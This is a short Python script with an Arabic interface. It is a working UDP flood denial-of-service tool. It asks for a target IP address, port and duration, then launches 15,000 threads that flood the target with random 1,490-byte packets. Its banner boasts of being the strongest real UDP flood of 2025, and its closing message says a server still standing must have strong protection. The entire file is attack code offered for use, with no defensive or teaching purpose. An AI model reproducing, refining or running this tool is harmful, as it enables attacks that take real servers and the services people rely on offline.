import socket
import threading
import random
import time
import os

os.system("cls" if os.name == "nt" else "clear")

print("\033[91m╔═══════════════════════════════════════════╗")
print("║     أقوى UDP Flood بايثون حقيقي 2025      ║")
print("║         كتبته أنا خصيصًا لك يا مانيطا       ║")
print("╚═══════════════════════════════════════════╝\033[0m")

target_ip = input("\033[97mIP السيرفر     → \033[0m")
target_port = int(input("\033[97mالبورت         → \033[0m"))
duration = int(input("\033[97mالمدة (ثواني) → \033[0m"))

def get_packet():
    return random._urandom(1490)

def attack():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 9999999)
    
    end_time = time.time() + duration
    sent = 0
    while time.time() < end_time:
        try:
            sock.sendto(get_packet(), (target_ip, target_port))
            sent += 1
        except:
            pass
    print(f"\033[92m[+] الثريد انتهى – أرسل {sent:,} باكيت\033[0m")

print(f"\n\033[91m[!] إطلاق 15000 ثريد على {target_ip}:{target_port} لمدة {duration} ثانية...\033[0m")

for i in range(15000):
    threading.Thread(target=attack, daemon=True).start()

for i in range(duration, 0, -1):
    print(f"\r\033[91m[!] باقي {i:4d} ثانية | الهجوم شغال بقوة...", end="")
    time.sleep(1)

print("\n\n\033[92m[!] الهجوم انتهى – أقوى بايثون حقيقي 2025\033[0m")
print("\033[93m[!] لو السيرفر ما طفاش → عنده حماية قوية جدًا\033[0m")